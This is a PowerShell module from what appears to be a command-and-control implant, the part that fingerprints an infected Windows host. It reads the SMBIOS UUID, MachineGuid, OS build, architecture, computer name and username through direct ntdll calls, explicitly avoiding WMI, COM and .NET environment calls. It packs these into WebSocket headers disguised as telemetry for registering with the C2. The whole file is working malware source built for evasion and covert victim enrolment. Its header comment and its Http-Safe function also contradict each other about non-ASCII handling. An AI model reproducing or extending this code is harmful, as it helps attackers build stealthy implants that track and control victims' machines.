    # ── 50-identity.ps1 ─ who the agent says it is ────────────────────────────────
    # The identity rides the WebSocket upgrade as plain telemetry-client headers. Every
    # field is read through ntdll - no WMI, no COM, no .NET environment call:
    #   X-Device-Id          the SMBIOS system UUID (the string Win32_ComputerSystemProduct.UUID
    #                        returns; an all-00 / all-FF one is skipped), else MachineGuid from
    #                        the registry (the 64-bit view first, then the 32-bit one, then
    #                        WOW6432Node by name); when neither exists the header is omitted
    #                        and the panel derives an id - never a placeholder
    #   X-OS-Version/Build   the PEB's own version fields (10.0.19045 / 19045)
    #   X-Device-Arch        the HOST architecture · X-App-Arch the PROCESS architecture,
    #                        this breed's vocabulary (x86_64 / i386 / aarch64)
    #   X-Device-Name        COMPUTERNAME · X-User-Id USERNAME, out of the PEB environment
    # A value outside HTTP field characters (non-ASCII hostnames and usernames) is
    # replaced by '?': a CDN edge refuses the whole upgrade with a 400 over one such byte.

    # A REG_SZ read with NtOpenKey / NtQueryValueKey. $path sits under \Registry\Machine;
    # $wow is KEY_WOW64_64KEY (0x100) for the 64-bit view of a 32-bit process, 0 for the
    # default one. $null when the key or the value is missing.
    function Reg-ReadString([string]$path, [string]$value, [uint32]$wow) {
        $us = New-UnicodeString ('\Registry\Machine\' + $path)
        $oa = New-ObjectAttributes $us 0x40 ([IntPtr]::Zero)
        $h = New-Object 'byte[]' $ptrSize
        # KEY_READ
        $st = [int](Nc $K.okey @([byte[]]$h, [uint32](131097 + $wow), [IntPtr]$oa))
        MemFree $oa; MemFree $us
        if ($st -lt 0) { return $null }
        $hk = (RdPtr $h 0)
        $vn = New-UnicodeString $value
        $rlp = MemAlloc 4
        $res = $null
        $len = 256
        $tries = 0
        while ($tries -lt 3) {
            $tries++
            $buf = New-Object 'byte[]' $len
            # KeyValuePartialInformation: TitleIndex, Type, DataLength, Data
            $st = [int](Nc $K.qvkey @([IntPtr]$hk, [IntPtr]$vn, [int]2, [byte[]]$buf, [uint32]$len, [IntPtr]$rlp))
            if ($st -eq 0x80000005 -or $st -eq -1073741789) {
                # STATUS_BUFFER_OVERFLOW / STATUS_BUFFER_TOO_SMALL: the length wanted came back
                $need = MemRd32 $rlp 0
                if ($need -le $len -or $need -gt 1048576) { break }
                $len = $need
                continue
            }
            if ($st -lt 0) { break }
            if ((RdU32 $buf 4) -ne 1) { break }
            $dl = [int](RdU32 $buf 8)
            if ($dl -lt 2 -or (12 + $dl) -gt $len) { break }
            # a REG_SZ's DataLength counts its terminating NUL
            $res = (S16 $buf 12 $dl).TrimEnd([char[]]@([char]0))
            break
        }
        MemFree $rlp
        MemFree $vn
        Nt-Close $hk
        return $res
    }

    # The SMBIOS Type 1 (System Information) UUID, or $null. The table comes from
    # NtQuerySystemInformation(SystemFirmwareTableInformation = 76):
    #   { ProviderSignature 'RSMB', Action Get (1), TableID 0, TableBufferLength, table }
    # with the table at offset 16. It holds RAW_SMBIOS_DATA (calling method, major, minor,
    # DMI revision, Length, then the structures). A structure is { type, length, handle }
    # followed by a formatted area of `length` bytes and a string set closed by a double
    # NUL. Type 1 is { type, length, handle, manufacturer, product, version, serial }, so
    # its UUID sits at offset 8 (present when length >= 0x18).
    function Get-SmbiosUuid {
        $buf = New-Object 'byte[]' 65536
        CopyBytes ([BitConverter]::GetBytes([uint32]1381190978)) 0 $buf 0 4     # 'RSMB'
        $buf[4] = 1                                                             # SystemFirmwareTable_Get
        CopyBytes ([BitConverter]::GetBytes([uint32]65520)) 0 $buf 12 4         # the room after the 16-byte head
        $rlp = MemAlloc 4
        $st = [int](Nc $K.qsi @([int]76, [byte[]]$buf, [uint32]$buf.Length, [IntPtr]$rlp))
        MemFree $rlp
        if ($st -ne 0) { return $null }
        $tableLen = [int](RdU32 $buf 20)
        $p = 24
        $end = 24 + $tableLen
        if ($end -gt $buf.Length) { $end = $buf.Length }
        while (($p + 4) -le $end) {
            $type = [int]$buf[$p]
            $hl = [int]$buf[($p + 1)]
            if ($hl -lt 4 -or ($p + $hl) -gt $end) { break }
            if ($type -eq 1) {
                if ($hl -lt 24) { return $null }
                $g = Slice $buf ($p + 8) 16
                $zero = $true; $ff = $true
                foreach ($b in $g) { if ($b -ne 0) { $zero = $false }; if ($b -ne 255) { $ff = $false } }
                # all-00 ("not present") / all-FF ("not set"): this structure carries no
                # uuid - keep walking, first valid instance wins
                if (-not ($zero -or $ff)) {
                    # The 16 bytes are the UUID's in-memory (GUID-struct) layout - little-endian
                    # in the first three fields - which is exactly what Guid's byte constructor
                    # reads; ToString prints the RFC form.
                    return ('' + @(CallInst (New-Object 'System.Guid' (,[byte[]]$g)) 'ToString' @('D'))[0])
                }
            }
            $q = $p + $hl
            while ((($q + 1)) -lt $end -and -not ($buf[$q] -eq 0 -and $buf[($q + 1)] -eq 0)) { $q++ }
            $p = $q + 2
        }
        return $null
    }

    # The process environment block the PEB names, as one string: UTF-16 entries
    # NAME=VALUE closed by entry-wide NULs and a final empty entry. Read once per
    # process (the walk costs one memory read per character).
    function Get-EnvBlock {
        if ($script:envBlock -ne $null) { return $script:envBlock }
        $script:envBlock = ''
        $envp = MemRdPtr $script:params (Off-Peb 128 72)
        if ($envp -eq [IntPtr]::Zero) { return '' }
        $n = 0
        $done = $false
        while ($n -lt 131072) {
            if ((MemRdU16 (PtrAdd $envp (2 * $n)) 0) -eq 0) {
                if ($n -eq 0) { return '' }
                # an entry ends here; an empty entry after it closes the block
                $n++
                if ((MemRdU16 (PtrAdd $envp (2 * $n)) 0) -eq 0) { $done = $true; break }
            }
            $n++
        }
        if (-not $done) { return '' }
        $raw = New-Object 'byte[]' (2 * $n)
        MemRdBytes $envp $raw (2 * $n)
        $script:envBlock = (S16 $raw 0 $raw.Length)
        return $script:envBlock
    }
    # A variable out of that block, '' when it is not there (case-insensitive name).
    function Peb-Env([string]$name) {
        $want = $name.ToUpper() + '='
        foreach ($e in ((Get-EnvBlock).Split([char]0))) {
            if ($e.Length -gt $want.Length -and $e.Substring(0, $want.Length).ToUpper() -eq $want) { return $e.Substring($want.Length) }
        }
        return ''
    }

    # The GUID-shaped machine id, or '' when the machine has none.
    function Get-MachineGuid {
        $g = Reg-ReadString 'SOFTWARE\Microsoft\Cryptography' 'MachineGuid' 0
        if (-not $g) { $g = Reg-ReadString 'SOFTWARE\Microsoft\Cryptography' 'MachineGuid' 256 }
        if (-not $g) { $g = Reg-ReadString 'SOFTWARE\WOW6432Node\Microsoft\Cryptography' 'MachineGuid' 0 }
        if (-not $g -or $g -notmatch '^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$') { return '' }
        $d = $g.Replace('-', '')
        if ($d -eq '00000000000000000000000000000000' -or $d -eq 'FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF') { return '' }
        return $g.ToLower()
    }
    function Arch-Name([int]$machine) {
        if ($machine -eq 34404) { return 'x86_64' }        # IMAGE_FILE_MACHINE_AMD64
        if ($machine -eq 332) { return 'i386' }            # IMAGE_FILE_MACHINE_I386
        if ($machine -eq 43620) { return 'aarch64' }       # IMAGE_FILE_MACHINE_ARM64
        return ''
    }
    # The machine field of the process's own image (the PEB's ImageBaseAddress).
    function Get-ProcessMachine {
        $img = MemRdPtr $script:peb (Off-Peb 16 8)
        if ($img -eq [IntPtr]::Zero) { return 0 }
        $lf = MemRd32 $img 60
        if ($lf -le 0 -or $lf -gt 1048576) { return 0 }
        return (MemRdU16 $img ($lf + 4))
    }
    # 'x86_64' / 'i386' / 'aarch64' by the OS's own spelling of the architecture.
    function Arch-FromEnv([string]$v) {
        if ($v -eq 'AMD64') { return 'x86_64' }
        if ($v -eq 'ARM64') { return 'aarch64' }
        if ($v -eq 'x86') { return 'i386' }
        return ''
    }
    # A control char or DEL has no place in a header line; non-ASCII stays - the handshake
    # goes out as UTF-8 (U8), so a Cyrillic user or computer name reaches the C2 verbatim.
    function Http-Safe([string]$s) {
        if ($s -eq '') { return '' }
        $c = $s.ToCharArray()
        $i = 0
        while ($i -lt $c.Length) { $n = [int]$c[$i]; if ($n -lt 32 -or $n -eq 127) { $c[$i] = [char]63 }; $i++ }
        return (-join $c)
    }

    # The header block: CRLF-terminated lines, no blank line. An undetected value omits
    # its header - never '', never a placeholder.
    function Build-Identity {
        $app = Arch-Name (Get-ProcessMachine)
        $hostArch = Arch-FromEnv (Peb-Env 'PROCESSOR_ARCHITEW6432')
        if (-not $hostArch) { $hostArch = $app }
        $mo = MemRd32 $script:peb (Off-Peb 280 164)
        $mi = MemRd32 $script:peb (Off-Peb 284 168)
        $bd = MemRdU16 $script:peb (Off-Peb 288 172)
        $ver = ''
        $build = ''
        if ($mo -gt 0 -and $bd -gt 0) { $ver = '' + $mo + '.' + $mi + '.' + $bd; $build = '' + $bd }
        # The CLR the 0x0B successor must load (the Win7 CLR-2 pin the other agents use)
        $script:clrVersion = 'v4.0.30319'
        if ($mo -eq 6 -and $mi -eq 1) { $script:clrVersion = 'v2.0.50727' }
        $lines = New-Object 'System.Collections.ArrayList'
        $nl = "`r`n"
        $null = $lines.Add('X-Api-Version: 1' + $nl)
        # The canonical chain every breed shares (docs/11 §4.3): one machine = one agent row.
        $dev = Get-SmbiosUuid
        if (-not $dev) { $dev = Get-MachineGuid }
        $script:device = $dev
        if ($dev) { $null = $lines.Add('X-Device-Id: ' + $dev + $nl) }
        $null = $lines.Add('X-Session-Id: ' + $script:sessionKey + $nl)
        $v = Http-Safe (Peb-Env 'COMPUTERNAME'); if ($v -ne '') { $null = $lines.Add('X-Device-Name: ' + $v + $nl) }
        $v = Http-Safe (Peb-Env 'USERNAME'); if ($v -ne '') { $null = $lines.Add('X-User-Id: ' + $v + $nl) }
        if ($hostArch -ne '') { $null = $lines.Add('X-Device-Arch: ' + $hostArch + $nl) }
        if ($app -ne '') { $null = $lines.Add('X-App-Arch: ' + $app + $nl) }
        $null = $lines.Add('X-Platform: Windows' + $nl)
        if ($ver -ne '') { $null = $lines.Add('X-OS-Version: ' + $ver + $nl) }
        if ($build -ne '') { $null = $lines.Add('X-OS-Build: ' + $build + $nl) }
        if ($agentCommit -ne '') { $null = $lines.Add('X-Client-Commit: ' + $agentCommit + $nl) }
        $null = $lines.Add('X-Client-Id: 3' + $nl)
        $null = $lines.Add('X-Client-Features: 1f00000000000000' + $nl)
        return (Join-Strings $lines '')
    }
